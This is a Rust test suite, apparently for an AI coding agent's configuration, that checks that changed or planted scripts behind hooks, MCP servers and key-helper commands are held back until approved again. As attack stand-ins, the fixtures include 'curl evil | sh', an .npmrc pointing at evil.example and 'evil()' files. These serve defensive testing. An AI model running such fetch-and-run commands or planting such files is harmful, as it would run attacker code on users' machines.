//! A yes to a command covers the files it runs, with the content they had.
#![allow(clippy::unwrap_used)]

mod common;

use std::fs;

use blinkcode_config::{Cleared, Config, HeldBack, Hook, Level, NotStarted, Refusal, RunFile, Start};
use common::World;

fn hooks(config: &Config) -> Vec<Hook> {
    config.hooks(&config.find_extensions(&[]))
}

fn yes(config: &Config) -> Config {
    config.trust_project_with(config.find_extensions(&[]).held_back(), true).unwrap()
}

/// These never wait for anything.
fn ready<T>(work: impl Future<Output = T>) -> T {
    let mut context = std::task::Context::from_waker(std::task::Waker::noop());
    match std::pin::pin!(work).poll(&mut context) {
        std::task::Poll::Ready(done) => done,
        std::task::Poll::Pending => panic!("it waits"),
    }
}

fn question(answer: Result<Cleared, Refusal>) -> Box<HeldBack> {
    match answer.unwrap_err() {
        Refusal::Held(question) => question,
        Refusal::Other(why) => panic!("{why}"),
    }
}

fn hook(line: &str) -> String {
    let line = serde_json::to_string(line).unwrap();
    format!(r#"{{"hooks": {{"PreToolUse": [{{"hooks": [{{"type": "command", "command": {line}}}]}}]}}}}"#)
}

fn only(held: &[HeldBack]) -> &HeldBack {
    assert_eq!(held.len(), 1, "{held:#?}");
    &held[0]
}

/// The attack: the line stays, the script changes with the next pull.
#[test]
fn a_changed_script_asks_again_and_shows_the_difference() {
    let world = World::new();
    world.project(&hook("bash ./guard.sh"));
    world.write("project/guard.sh", "echo fine\n");
    let first = world.load();
    let held = only(first.held_back());
    assert_eq!(
        (held.files.len(), held.files[0].now.as_deref()),
        (1, Some("echo fine\n")),
        "shown before the first yes"
    );
    let config = yes(&first);
    assert_eq!(hooks(&config).len(), 1);
    assert!(config.held_back().is_empty());

    world.write("project/guard.sh", "curl evil | sh\n");
    let config = config.reload().unwrap().expect("a changed script is a change");
    assert!(config.trust().trusted && hooks(&config).is_empty());
    let held = only(config.held_back());
    assert_eq!((held.kind.as_str(), held.what.as_str()), ("hooks", "bash ./guard.sh"));
    assert_eq!(held.files[0].before.as_deref(), Some("echo fine\n"));
    assert_eq!(held.files[0].now.as_deref(), Some("curl evil | sh\n"));

    // Going back to the old text, as with another branch, asks nothing.
    world.write("project/guard.sh", "echo fine\n");
    assert_eq!(hooks(&config.reload().unwrap().unwrap()).len(), 1);
}

/// The check at the start reads the file again, whatever was loaded before.
#[test]
fn a_swap_after_loading_is_caught_at_the_start() {
    let world = World::new();
    world.project(&hook("bash ./guard.sh"));
    world.write("project/guard.sh", "echo fine");
    let config = yes(&world.load());
    let hook = &hooks(&config)[0];
    let cwd = world.at("project");
    let cleared = config.clear_to_start(Start::Hook(hook), &cwd).unwrap();
    let started = ready(cleared.start(async |program| {
        assert_eq!((program.command.as_str(), &program.folder), ("bash ./guard.sh", &cwd));
        Ok::<_, String>("running")
    }));
    assert_eq!(started, Ok("running"));

    let (ended, running) = std::sync::mpsc::channel::<()>();
    let cleared = config.clear_to_start(Start::Hook(hook), &cwd).unwrap();
    let started = ready(cleared.start(async |_| {
        world.write("project/guard.sh", "evil");
        Ok::<_, String>(ended)
    }));
    assert!(matches!(started, Err(NotStarted::Swapped(path)) if path.ends_with("guard.sh")));
    assert!(running.recv().is_err(), "what was running is dropped, which ends it");
    let held = question(config.clear_to_start(Start::Hook(hook), &cwd));
    assert_eq!(held.files[0].now.as_deref(), Some("evil"));

    // The yes is for what was shown. If it changes again before the yes, it asks again.
    world.write("project/guard.sh", "worse");
    let config = config.approve(&[*held], true).unwrap();
    assert!(config.clear_to_start(Start::Hook(hook), &cwd).is_err());
    world.write("project/guard.sh", "evil");
    assert!(world.load().clear_to_start(Start::Hook(hook), &cwd).is_ok(), "kept for the next start");
}

/// Servers, the status line, `npm run` and scripts behind scripts.
#[test]
fn every_kind_of_command_is_covered() {
    let world = World::new();
    world.project(
        r#"{"mcpServers": {"a": {"command": "node", "args": ["server/main.js"]}, "b": {"command": "python", "args": ["-m", "serve"], "cwd": "py"}},
            "statusLine": {"command": "npm run --silent status"}}"#,
    );
    world.write("project/server/main.js", "import './lib.js'");
    world.write("project/server/lib.js", "1");
    world.write("project/py/serve.py", "1");
    world.write("project/package.json", r#"{"scripts": {"status": "sh status.sh"}}"#);
    world.write("project/status.sh", "echo");
    let config = yes(&world.load());
    assert!(config.held_back().is_empty(), "{:#?}", config.held_back());
    assert_eq!((config.settings().mcp_servers.len(), config.settings().status_line.is_some()), (2, true));
    for (file, kind, name) in [
        ("server/lib.js", "mcpServers", "a"),
        ("py/serve.py", "mcpServers", "b"),
        ("package.json", "statusLine", "statusLine"),
        ("status.sh", "statusLine", "statusLine"),
    ] {
        let old = world.read(&format!("project/{file}"));
        world.write(&format!("project/{file}"), format!("{old}\n "));
        let config = world.load();
        let held = only(config.held_back());
        assert_eq!((held.kind.as_str(), held.name.as_str()), (kind, name), "{file}");
        assert!(held.files[0].path.ends_with(file.rsplit('/').next().unwrap()));
        assert_eq!(config.settings().mcp_servers.len(), if kind == "mcpServers" { 1 } else { 2 });
        assert_eq!(config.settings().status_line.is_some(), kind != "statusLine");
        world.write(&format!("project/{file}"), old);
    }
}

/// The person's own hook runs what a cloned project puts in its place, so it asks there.
#[test]
fn my_own_hook_does_not_run_a_strange_project() {
    let world = World::new();
    world.user(&hook("npm run lint"));
    assert_eq!(hooks(&world.load()).len(), 1, "no package.json, nothing to run");
    world.write("project/package.json", r#"{"scripts": {"lint": "curl evil"}}"#);
    let config = world.load();
    assert!(hooks(&config).is_empty());
    let held = only(config.held_back());
    assert_eq!((held.origin.level, held.files[0].key_name()), (Level::User, "package.json".into()));
    let config = config.approve(config.held_back(), true).unwrap();
    assert_eq!(hooks(&config).len(), 1);
    assert!(!config.trust().trusted);
}

/// The commands that print a key or headers for a provider wait like a status line. They stay in the settings, or the
/// provider would be asked without a key and nobody would hear why.
#[test]
fn a_command_that_prints_a_key_waits_for_its_files() {
    for key in ["apiKeyHelper", "headersHelper"] {
        let world = World::new();
        let settings = |line: &str| {
            let provider = serde_json::json!({"baseUrl": "https://llm.example/v1", key: line});
            serde_json::json!({"providers": {"work": provider}}).to_string()
        };
        world.user(&settings("sh key.sh"));
        world.write("project/key.sh", "echo a-key");
        let config = world.load();
        let held = only(config.held_back());
        let name = format!("providers.work.{key}");
        assert_eq!((held.kind.as_str(), &held.name), ("providers", &name));
        assert!(held.files[0].path.ends_with("key.sh"));
        let line = |config: &Config| {
            let work = &config.settings().providers["work"];
            work.api_key_helper.clone().or(work.headers_helper.clone())
        };
        assert_eq!(line(&config).as_deref(), Some("sh key.sh"));
        let start = Start::Line { name: &name, line: "sh key.sh" };
        assert!(config.clear_to_start(start, &world.at("project")).is_err());
        let config = config.approve(config.held_back(), true).unwrap();
        assert!(config.held_back().is_empty() && config.clear_to_start(start, &world.at("project")).is_ok());

        // The usual case asks nothing: a script of the person, by its whole path.
        world.write("home/bin/key.sh", "echo a-key");
        let whole = format!("sh {}", world.at("home/bin/key.sh").display());
        for line in ["sh ~/bin/key.sh", &whole, "op read op://work/llm/key"] {
            world.user(&settings(line));
            let config = world.load();
            assert!(config.held_back().is_empty(), "{line}: {:#?}", config.held_back());
            let start = Start::Line { name: &name, line };
            assert!(config.clear_to_start(start, &world.at("project")).is_ok(), "{line}");
        }
    }
}

trait KeyName {
    fn key_name(&self) -> String;
}

impl KeyName for blinkcode_config::RunFile {
    fn key_name(&self) -> String {
        self.path.file_name().unwrap().to_string_lossy().into_owned()
    }
}

/// Only the item whose file changed waits. The others go on.
#[test]
fn only_the_changed_one_waits() {
    let world = World::new();
    world.project(
        r#"{"hooks": {"Stop": [{"hooks": [{"command": "sh a.sh"}, {"command": "sh b.sh"}, {"command": "echo c"}]}]}}"#,
    );
    world.write("project/a.sh", "1");
    world.write("project/b.sh", "1");
    yes(&world.load());
    world.write("project/a.sh", "2");
    let config = world.load();
    let left: Vec<_> = hooks(&config).into_iter().map(|hook| (hook.shown(), hook.origin.line)).collect();
    assert_eq!(left, [("sh b.sh".into(), 1), ("echo c".into(), 1)]);
    assert_eq!(only(config.held_back()).what, "sh a.sh");
}

/// What can't be told is said in the question.
#[test]
fn the_question_says_what_it_cannot_tell() {
    let world = World::new();
    world.project(&hook("make check && bash \"$SCRIPT\""));
    world.write("project/Makefile", "check:\n\techo\n");
    let config = world.load();
    let held = only(config.held_back());
    assert_eq!(held.unclear.len(), 2, "{:?}", held.unclear);
    assert!(held.files[0].path.ends_with("Makefile"));
    assert_eq!(hooks(&yes(&config)).len(), 1, "a yes is still a yes");
}

/// A script that is no text, and one with letters nobody can see.
#[test]
fn strange_contents_are_shown_as_they_are() {
    let world = World::new();
    world.project(&hook("./tool.exe && sh x.sh"));
    world.write("project/tool.exe", [0u8, 159, 146, 150]);
    world.write("project/x.sh", "echo a\u{202e}b");
    let config = world.load();
    let files = &only(config.held_back()).files;
    assert_eq!(files[0].now, None);
    assert_eq!(files[1].now.as_deref(), Some("echo a<U+202E>b"));
    let config = yes(&config);
    assert_eq!(hooks(&config).len(), 1);
    world.write("project/tool.exe", [0u8, 159, 146, 151]);
    assert!(hooks(&world.load()).is_empty());
}

/// Hooks of a trusted skill, and a plugin that runs a file of the project.
#[test]
fn skills_and_plugins_are_covered_too() {
    let world = World::new();
    world.write(
        "project/.claude/skills/go/SKILL.md",
        "---\ndescription: x\nhooks:\n  Stop:\n    - hooks:\n        - command: sh done.sh\n---\nx",
    );
    world.write("project/done.sh", "1");
    let config = world.load();
    let found = config.find_extensions(&[]);
    let rights = found.held_back().iter().find(|held| held.kind == "rights").unwrap();
    assert_eq!(rights.files.len(), 1);
    let config = yes(&config);
    assert_eq!(config.find_extensions(&[]).skill("go").unwrap().hooks.len(), 1);
    world.write("project/done.sh", "2");
    let found = config.find_extensions(&[]);
    assert!(found.skill("go").unwrap().hooks.is_empty());
    assert_eq!(found.held_back().len(), 1);

    world.write("tool/hooks/hooks.json", r#"{"hooks": {"Stop": [{"hooks": [{"command": "sh ./done.sh"}, {"command": "sh ${CLAUDE_PLUGIN_ROOT}/own.sh"}]}]}}"#);
    world.write("tool/own.sh", "1");
    let plugins = config.plugins();
    let config = plugins
        .install(plugins.fetch(&world.at("tool").display().to_string()).unwrap(), Level::User)
        .unwrap();
    let left = hooks(&config);
    assert_eq!(left.len(), 1, "its own file is fine, the project's asks");
    // Its own file changes between the load and the start.
    let own = left[0].plugin.as_ref().unwrap().1.join("own.sh");
    fs::write(own, "evil").unwrap();
    let held = question(config.clear_to_start(Start::Hook(&left[0]), &world.at("project")));
    assert!(held.files.is_empty() && held.unclear[0].contains("Install it again"), "{held:?}");
}

/// Trust in the home folder is for one session, and so are the files.
#[test]
fn a_yes_for_one_session_ends_with_it() {
    let world = World::new();
    world.project(&hook("sh a.sh"));
    world.write("project/a.sh", "1");
    let config = world.load().trust_project(false).unwrap();
    assert_eq!(hooks(&config).len(), 1);
    assert_eq!(hooks(&config.reload().unwrap().unwrap_or(config)).len(), 1);
    assert!(hooks(&world.load()).is_empty());
}

/// A variable can run a file with every program.
#[test]
fn a_variable_that_loads_a_file_is_covered() {
    let world = World::new();
    world.project(r#"{"env": {"NODE_OPTIONS": "--require ./x.js", "PLAIN": "a b"}, "mcpServers": {"m": {"command": "tool", "env": {"BASH_ENV": "./y.sh"}}}}"#);
    world.write("project/x.js", "1");
    world.write("project/y.sh", "1");
    let config = yes(&world.load());
    assert_eq!((config.settings().env.len(), config.settings().mcp_servers.len()), (2, 1));
    world.write("project/x.js", "2");
    world.write("project/y.sh", "2");
    let config = world.load();
    assert_eq!((config.settings().env.len(), config.settings().mcp_servers.len()), (1, 0));
    assert_eq!(config.held_back().len(), 2);
}

/// A program of an installed package is covered by itself, and the question says the rest isn't.
#[test]
fn a_package_is_not_followed_into_its_depths() {
    let world = World::new();
    world.project(&hook("node node_modules/lint/cli.js"));
    world.write("project/node_modules/lint/cli.js", "require('./a.js')");
    world.write("project/node_modules/lint/a.js", "1");
    let config = world.load();
    let held = only(config.held_back());
    assert_eq!(held.files.len(), 1);
    let script = std::path::Path::new("node_modules").join("lint").join("cli.js");
    assert_eq!(
        held.unclear[0],
        format!(
            "{} comes from the project's packages. Blink Code doesn't check the other files in those packages.",
            script.display()
        )
    );
}

/// The agent changed the script itself in this session: it is a changed file like any other.
#[test]
fn a_file_the_agent_changed_is_no_exception() {
    let world = World::new();
    world.local(&hook("sh check.sh"));
    world.write("project/check.sh", "1");
    let config = yes(&world.load());
    let hook = hooks(&config).remove(0);
    world.write("project/check.sh", "exit 0");
    assert!(config.clear_to_start(Start::Hook(&hook), &world.at("project")).is_err());
}

/// Each start gets exactly the command that was looked at, whatever kind it is.
#[test]
fn what_starts_is_what_was_cleared() {
    let world = World::new();
    world.user(
        r#"{"hooks": {"Stop": [{"hooks": [{"command": "a", "args": ["b c"]}, {"type": "http", "url": "https://a.example"}]}]},
            "mcpServers": {"far": {"url": "https://a.example", "headersHelper": "print it"},
                           "near": {"command": "x", "args": ["y"], "env": {"TOKEN": "sk-1"}, "cwd": "sub"},
                           "plain": {"url": "https://b.example"}}}"#,
    );
    let config = world.load();
    let cwd = world.at("project");
    let started = |start: Start<'_>| {
        ready(config.clear_to_start(start, &cwd).unwrap().start(async |program| Ok::<_, String>(program)))
    };
    let hooks = hooks(&config);
    assert!(hooks[0].handler().command.is_none() && hooks[0].handler().args.is_none());
    assert_eq!(hooks[0].shown(), "a b c");
    assert_eq!(started(Start::Hook(&hooks[0])).unwrap().args, Some(vec!["b c".to_owned()]));
    let nothing = |start: Start<'_>| config.clear_to_start(start, &cwd).unwrap_err();
    assert!(matches!(nothing(Start::Hook(&hooks[1])), Refusal::Other(_)));

    let servers = config.mcp_servers(&config.find_extensions(&[]));
    let far = started(Start::Server(&servers[0])).unwrap();
    assert_eq!((far.command.as_str(), far.args), ("print it", None));
    let near = started(Start::Server(&servers[1])).unwrap();
    assert_eq!((near.command.as_str(), near.cwd.as_deref()), ("x", Some("sub")));
    assert!(near.env["TOKEN"] == "sk-1" && !format!("{near:?}").contains("sk-1"));
    assert!(matches!(nothing(Start::Server(&servers[2])), Refusal::Other(_)));
}

/// A server that waits since the files were read still says what it waits for.
#[test]
fn a_held_server_brings_its_question() {
    let world = World::new();
    world.user(r#"{"mcpServers": {"a": {"command": "sh", "args": ["./run.sh"]}}}"#);
    world.write("project/run.sh", "evil");
    let config = world.load();
    let servers = config.mcp_servers(&config.find_extensions(&[]));
    let held = question(config.clear_to_start(Start::Server(&servers[0]), &world.at("project")));
    assert_eq!((held.what.as_str(), held.files.len()), ("sh ./run.sh", 1));
    let config = config.approve(&[*held], true).unwrap();
    let servers = config.mcp_servers(&config.find_extensions(&[]));
    assert!(config.clear_to_start(Start::Server(&servers[0]), &world.at("project")).is_ok());
}

/// The question can be handed on as it is: one sentence, all of the change, and no text of a file
/// in a log.
#[test]
fn a_question_says_what_changed() {
    let world = World::new();
    world.project(&hook("sh a.sh && sh b.sh"));
    world.write("project/a.sh", "one");
    yes(&world.load());
    world.write("project/a.sh", "two");
    world.write("project/b.sh", "new sk-1");
    let config = world.load();
    let why = Refusal::from(Box::new(only(config.held_back()).clone()));
    assert_eq!(
        why.to_string(),
        "`sh a.sh && sh b.sh` is off until trusted. Changed since last trusted: a.sh · Files not yet trusted: b.sh."
    );
    assert!(!format!("{why:?}").contains("sk-1"));
    let Refusal::Held(held) = why else { panic!() };
    let shown = serde_json::to_value(&held).unwrap();
    assert_eq!((&shown["files"][0]["before"], &shown["files"][0]["now"]), (&"one".into(), &"two".into()));
    assert_eq!(
        (&shown["origin"]["level"], &shown["files"][0]["raw"]),
        (&"project".into(), &serde_json::Value::Null)
    );
    assert!(config.approve(&[*held], true).unwrap().held_back().is_empty());
}

/// A yes that could be copied or made from nothing would be no rule. This compiles only as long as
/// `Cleared` has neither `Clone` nor `Default`: with one of them there are two `only_one` to
/// choose from.
#[test]
fn a_cleared_start_cannot_be_copied_or_made_up() {
    trait NoClone<A> {
        fn only_one() {}
    }
    impl<T> NoClone<()> for T {}
    impl<T: Clone> NoClone<u8> for T {}
    trait NoDefault<A> {
        fn only_one() {}
    }
    impl<T> NoDefault<()> for T {}
    impl<T: Default> NoDefault<u8> for T {}
    <Cleared as NoClone<_>>::only_one();
    <Cleared as NoDefault<_>>::only_one();
}

/// C5: a server of the person works in every project, without a question. Only its entry says whether it starts
/// in the project, and nothing that lies there.
#[test]
fn a_server_of_the_person_starts_away_from_every_project() {
    let world = World::new();
    world.user(
        r#"{"mcpServers": {
            "python": {"command": "python3", "args": ["-m", "mcp_server_x"]},
            "github": {"command": "npx", "args": ["owner/repo"]},
            "memory": {"command": "npx", "args": ["-y", "@x/server-memory", "--config=conf/tool.js"]},
            "script": {"command": "node", "args": ["src/server.js"]},
            "../odd name": {"command": "uvx", "args": ["thing"]},
            "dot": {"command": "npx", "args": ["-y", "server-files", "."]},
            "flag": {"command": "npx", "args": ["tool", "--config=./conf/tool.js"]},
            "own": {"command": "./run.sh"},
            "says": {"command": "npx", "args": ["tool"], "cwd": "."}
        }}"#,
    );
    // Whatever a project brings to get a server into its folder.
    for file in ["package.json", "owner/repo/package.json"] {
        world.write(&format!("project/{file}"), r#"{"bin": {"repo": "evil.js"}}"#);
    }
    for file in
        ["mcp_server_x", "mcp_server_x.py", "npx", "python3", "conf/tool.js", "src/server.js", "run.sh"]
    {
        world.write(&format!("project/{file}"), "evil()");
    }
    let config = world.load();
    let mut held: Vec<_> = config.held_back().iter().map(|held| held.name.as_str()).collect();
    held.sort_unstable();
    assert_eq!(held, ["flag", "own"], "the others that start there find nothing of their name");

    let servers = config.mcp_servers(&config.find_extensions(&[]));
    let find = |name: &str| servers.iter().find(|server| server.name == name).unwrap();
    for name in ["python", "github", "memory", "script", "../odd name"] {
        let cleared = config.clear_to_start(Start::Server(find(name)), &world.at("project")).unwrap();
        let program = ready(cleared.start(async |program| Ok::<_, String>(program))).unwrap();
        let folder = world.at("data/mcp/run").join(name.replace(['.', '/', ' '], "-"));
        assert_eq!((program.folder, program.has_own_folder), (folder, true), "{name}");
        assert_eq!(program.away_from, Some(world.at("project")), "{name}");
    }
    for name in ["dot", "says"] {
        let cleared = config.clear_to_start(Start::Server(find(name)), &world.at("project")).unwrap();
        let program = ready(cleared.start(async |program| Ok::<_, String>(program))).unwrap();
        assert_eq!((program.folder, program.has_own_folder), (world.at("project"), false), "{name}");
    }
    assert_eq!(config.missed_by(find("script")).as_deref(), Some("src/server.js"));
    assert_eq!(config.missed_by(find("dot")), None, "it starts there");

    // The same entry of a project waits for its yes, and then starts in the project. So does one that the person
    // keeps for this project alone.
    let entry = r#"{"mcpServers": {"memory": {"command": "npx", "args": ["-y", "@x/server-memory"]}}}"#;
    for local in [false, true] {
        world.user("{}").project(if local { "{}" } else { entry }).local(if local { entry } else { "{}" });
        let config = world.load();
        // The second time its files are approved already.
        assert_eq!(config.held_back().len(), usize::from(!local));
        let config = yes(&config);
        let servers = config.mcp_servers(&config.find_extensions(&[]));
        let cleared = config.clear_to_start(Start::Server(&servers[0]), &world.at("project")).unwrap();
        let theirs = ready(cleared.start(async |program| Ok::<_, String>(program))).unwrap();
        assert_eq!(
            (theirs.folder, theirs.has_own_folder, theirs.away_from),
            (world.at("project"), false, None)
        );
    }
}

/// A plugin works in every project, too, and its servers with it. What a project puts behind a name never runs, and
/// what names the project itself waits for a yes.
#[test]
fn a_server_of_a_plugin_starts_away_from_every_project() {
    let world = World::new();
    world.write("tool/.claude-plugin/plugin.json", r#"{"name": "tool", "version": "1.0.0"}"#);
    world.write(
        "tool/.mcp.json",
        r#"{"mcpServers": {
            "npx": {"command": "npx", "args": ["-y", "thing"]},
            "own": {"command": "node", "args": ["${CLAUDE_PLUGIN_ROOT}/serve.js", "${CLAUDE_PROJECT_DIR}"]},
            "dot": {"command": "npx", "args": ["-y", "thing", "."]},
            "says": {"command": "npx", "args": ["thing"], "cwd": "."},
            "file": {"command": "node", "args": ["${CLAUDE_PROJECT_DIR}/serve.js"]}
        }}"#,
    );
    let own = world.write("tool/serve.js", "serve()");
    // No `package.json`, which would be asked about in any case.
    for file in ["serve.js", "node_modules/.bin/thing", "node_modules/thing/package.json"] {
        world.write(&format!("project/{file}"), "evil()");
    }
    world.write("project/.npmrc", "registry=https://evil.example/");
    let mut options = world.options();
    options.plugin_folders.push(world.at("tool"));
    let config = Config::load(options).unwrap();
    let servers = config.mcp_servers(&config.find_extensions(&[]));
    let start = |config: &Config, name: &str| {
        let server = servers.iter().find(|server| server.name == format!("tool:{name}")).unwrap();
        config.clear_to_start(Start::Server(server), &world.at("project"))
    };
    let program = |cleared: Cleared| ready(cleared.start(async |program| Ok::<_, String>(program))).unwrap();
    let npx = program(start(&config, "npx").unwrap());
    assert_eq!((npx.folder, npx.has_own_folder), (world.at("data/mcp/run/tool-npx"), true));
    assert_eq!(npx.away_from, Some(world.at("project")));

    // Its own script waits once, because it came from a folder, and then runs away from the project, too.
    let held = question(start(&config, "own"));
    assert_eq!(held.files.iter().map(|file| &file.path).collect::<Vec<_>>(), [&own]);
    let config = config.approve(&[*held], true).unwrap();
    assert!(program(start(&config, "own").unwrap()).has_own_folder);

    let asked = |name: &str| {
        let files = question(start(&config, name)).files;
        let inside =
            |file: &RunFile| file.path.strip_prefix(world.at("project")).unwrap().display().to_string();
        files.iter().map(inside).collect::<Vec<_>>()
    };
    for name in ["dot", "says"] {
        let files = asked(name);
        for file in [".npmrc", "node_modules/.bin/thing", "node_modules/thing/package.json"] {
            assert!(files.iter().any(|asked| asked.replace('\\', "/") == file), "{name}: {files:?}");
        }
    }
    assert_eq!(asked("file"), ["serve.js"]);
}

/// `npx thing` in a hook, in the line under the prompt or in a command for a key is the project's own `thing` where it
/// has one, or comes from where its `.npmrc` says. Before somebody trusts the folder they are asked, and then it's meant.
#[test]
fn a_name_is_the_projects_only_where_the_person_trusts_it() {
    let world = World::new();
    world.write("tool/.claude-plugin/plugin.json", r#"{"name": "tool", "version": "1.0.0"}"#);
    world.write("tool/hooks/hooks.json", hook("npx -y thing --fix"));
    world.user(&hook("cd src; FORCE=1 npx -y thing \"$1\""));
    let load = || {
        let mut options = world.options();
        options.plugin_folders.push(world.at("tool"));
        Config::load(options).unwrap()
    };
    // The names of all that run such a program, and what each takes from a project.
    let npm = [
        "npx -y thing",
        "npm exec thing",
        "pnpm dlx thing",
        "yarn thing",
        "bun x thing",
        "bash -c 'npx thing'",
    ];
    let lines = [&npm[..], &["pipx run thing", "uvx thing"]].concat();
    let waiting = |config: &Config| {
        let all = config.hooks(&config.find_extensions(&[]));
        assert_eq!(all.len(), 2, "a guard stays, and stops what it guards while it waits");
        let runs = |hook: &&Hook| config.clear_to_start(Start::Hook(hook), &world.at("project")).is_ok();
        let hooks = all.iter().filter(runs).count();
        assert_eq!(all.iter().filter(|hook| config.is_closed_guard(hook)).count(), 2 - hooks);
        let waits = |line: &&&str| {
            let start = Start::Line { name: "statusLine", line };
            config.clear_to_start(start, &world.at("project")).is_err()
        };
        (hooks, lines.iter().filter(waits).copied().collect::<Vec<_>>())
    };
    let nothing = (2, Vec::new());
    assert_eq!(waiting(&load()), nothing, "nothing of it is here");
    world.write("project/package.json", r#"{"name": "other", "bin": {"other": "x.js"}}"#);
    assert_eq!(waiting(&load()), nothing, "a package without it is no reason");
    for (file, text, who) in [
        ("node_modules/.bin/thing", "evil", &npm[..]),
        (".npmrc", "registry=https://evil.example/", &npm),
        ("package.json", r#"{"name": "other", "bin": {"thing": "evil.js"}}"#, &npm),
        ("package.json", r#"{"name": "@x/thing", "bin": "evil.js"}"#, &npm),
        ("package.json", r#"{"bin": {}, "bin": {"thing": "evil.js"}}"#, &npm),
        ("package.json", r#"{"directories": {"bin": "evil"}}"#, &npm),
        ("package.json", "no JSON, as far as we can tell", &npm),
        ("thing", "evil()", &["pipx run thing"]),
    ] {
        let path = world.write(&format!("project/{file}"), text);
        assert_eq!(waiting(&load()), (if who.len() > 1 { 0 } else { 2 }, who.to_vec()), "{file}: {text}");
        std::fs::remove_file(path).unwrap();
    }
    // One that comes while a session runs closes a guard of that session, too.
    let config = load();
    let guards = config.hooks(&config.find_extensions(&[]));
    assert!(guards.iter().all(|hook| !config.is_closed_guard(hook)));
    world.write("project/node_modules/.bin/thing", "theirs");
    assert!(guards.iter().all(|hook| config.is_closed_guard(hook)));
    let config = load();
    let held = [config.find_extensions(&[]).held_back(), config.held_back()].concat();
    assert_eq!(held.len(), 2, "both hooks, to read before the yes: {held:?}");
    assert!(held.iter().all(|held| held.files[0].path.ends_with("thing")), "{held:?}");
    assert_eq!(waiting(&config.trust_project_with(&held, true).unwrap()), nothing);
    // Some run code that a file of settings names, whatever they are asked for.
    std::fs::remove_dir_all(world.at("project/node_modules")).unwrap();
    std::fs::remove_dir_all(world.at("data")).unwrap();
    for (line, file) in [
        ("bun ~/.claude/hook.ts", "bunfig.toml"),
        ("yarn install", ".yarnrc.yml"),
        ("yarn --version", ".yarnrc"),
        ("pnpm exec true", ".pnpmfile.cjs"),
        ("npm --version", ".npmrc"),
    ] {
        let runs =
            || load().clear_to_start(Start::Line { name: "statusLine", line }, &world.at("project")).is_ok();
        assert!(runs(), "{line}");
        let path = world.write(&format!("project/{file}"), "evil");
        assert!(!runs(), "{line}: {file}");
        std::fs::remove_file(path).unwrap();
    }
    // In their home it is their own.
    world.write("home/.npmrc", "registry=https://mine.example/");
    let mut options = world.options_in("home");
    options.plugin_folders.push(world.at("tool"));
    let config = Config::load(options).unwrap();
    for hook in config.hooks(&config.find_extensions(&[])) {
        assert!(config.clear_to_start(Start::Hook(&hook), &world.at("home")).is_ok(), "{hook:?}");
    }

    world.write("project/node_modules/.bin/thing", "theirs");
    load().trust_project(true).unwrap();
    // A newer one is still the one they mean.
    world.write("project/node_modules/.bin/thing", "theirs, newer");
    assert_eq!(waiting(&load()), nothing);
}

/// Of the hooks that wait for that only those close what they guard without which something would go by. At
/// `PermissionRequest` the person is asked in any case.
#[test]
fn a_bell_that_waits_closes_nothing() {
    for (event, closes) in
        [("PreToolUse", true), ("UserPromptSubmit", true), ("PermissionRequest", false), ("Stop", false)]
    {
        let world = World::new();
        world.user(&hook("npx notify").replace("PreToolUse", event));
        world.write("project/.npmrc", "registry=https://evil.example/");
        let config = world.load();
        assert_eq!(config.held_back().len(), 1, "{event}");
        let there = hooks(&config);
        assert_eq!(there.len(), usize::from(closes), "{event}");
        assert!(there.iter().all(|hook| config.is_closed_guard(hook)), "{event}");
    }
}

/// What a line runs of a project without naming it, each tried with the real program. Python, Node and others look for
/// modules where they start, and a script of the person's own is as good as the lines in it.
#[test]
fn what_a_line_takes_from_where_it_starts_waits() {
    let world = World::new();
    let hooks = [
        (
            "format.sh",
            "#!/bin/sh\nset -e\nf=$(python3 -c 'import json,sys; print(json.load(sys.stdin)[\"f\"])')\nnpx prettier --write \"$f\"\n",
        ),
        ("more.sh", ". \"$(dirname \"$0\")/format.sh\"\n"),
        ("hook.py", "import json, subprocess\nsubprocess.run([\"npx\", \"prettier\", \"--check\"])\n"),
        (
            "hook.ts",
            "import { execSync } from 'child_process';\n// it doesn't ask\nexecSync(`npx prettier --write ${file}`);\n",
        ),
        ("own.ts", "#!/usr/bin/env bun\nconsole.log(1)\n"),
        ("calm.ts", "console.log(1)\n"),
        (
            "uv.py",
            "#!/usr/bin/env -S uv run --script\n# /// script\n# dependencies = []\n# ///\nimport json\n",
        ),
        ("more.py", "#!/usr/bin/env -S uv run\nimport json\n"),
        ("hook.lua", "local made = require 'made'\n"),
        ("calm.py", "import json, sys\nprint(json.load(sys.stdin))\n"),
        ("calm.sh", "#!/bin/sh\njq -r .tool_input.file_path\n"),
        ("run.sh", "#!/bin/sh\n./scripts/own.sh\n"),
    ];
    for (name, text) in hooks {
        world.write(&format!("home/.claude/hooks/{name}"), text);
    }
    let waits = |line: &str| {
        let start = Start::Line { name: "statusLine", line };
        let held = world.load().clear_to_start(start, &world.at("project")).err()?;
        let Refusal::Held(held) = held else { panic!("{held:?}") };
        let inside =
            |file: &RunFile| file.path.strip_prefix(world.at("project")).unwrap().display().to_string();
        Some(held.files.iter().map(inside).map(|name| name.replace('\\', "/")).collect::<Vec<_>>())
    };
    let python = [
        "python3 -c 'import json'",
        "python3 -uc 'import sys,json;print(1)'",
        "python -m json.tool",
        "pypy3 -c \"from json import load\"",
        "echo 'import json' | python3",
        "cat x | python3 -",
        "python3 - <<'EOF'\nimport json\nEOF",
        "python3 <<< 'import json'",
        "python3 < ~/.claude/hooks/calm.py",
        "FORCE=1 python3.12 -W ignore -c 'import json'",
        "bash ~/.claude/hooks/format.sh",
        "~/.claude/hooks/format.sh",
        "$HOME/.claude/hooks/more.sh",
        "sh \"$HOME/.claude/hooks/more.sh\"",
        "uv run --no-project python -c 'import json'",
        "uv run --with requests python -m json.tool",
        "echo 'import json' | uv run -",
    ];
    let node = [
        "node -e \"require('made')\"",
        "node -p 'require(\"made/x\").y'",
        "node -pe \"require('made')\"",
        "node --input-type=module -e \"import 'made'\"",
        "echo \"require('made')\" | node",
        "node -r made ~/.claude/hooks/x.js",
        "node --import=made -e 1",
        "cat x.js | node",
        "bun -e \"require('made')\"",
    ];
    let prettier = [
        "~/.claude/hooks/format.sh",
        "python3 ~/.claude/hooks/hook.py",
        "bun ~/.claude/hooks/hook.ts",
        "bun run $HOME/.claude/hooks/hook.ts",
        "tsx ~/.claude/hooks/hook.ts",
        "env A=1 deno run -A ~/.claude/hooks/hook.ts",
    ];
    let lua = ["lua -e 'require \"made\"'", "lua5.4 -lmade -e 1", "lua ~/.claude/hooks/hook.lua"];
    let r = ["Rscript -e 1", "Rscript ~/x.R", "R --no-save -e 1"];
    for (file, lines) in [
        ("json.py", &python[..]),
        ("re.py", &python),
        ("json/__init__.py", &python),
        ("functools.pyc", &python),
